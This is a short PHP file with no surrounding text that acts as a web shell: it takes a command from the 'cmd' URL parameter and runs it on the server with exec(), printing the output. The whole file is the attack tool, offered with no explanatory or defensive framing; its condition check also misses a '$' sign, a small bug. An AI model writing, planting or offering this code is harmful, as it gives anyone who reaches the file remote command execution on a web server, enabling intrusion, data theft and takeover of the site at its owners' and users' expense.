<?php
$cmd = $_GET['cmd'];
if (cmd){
    echo(exec($cmd));
}
?>
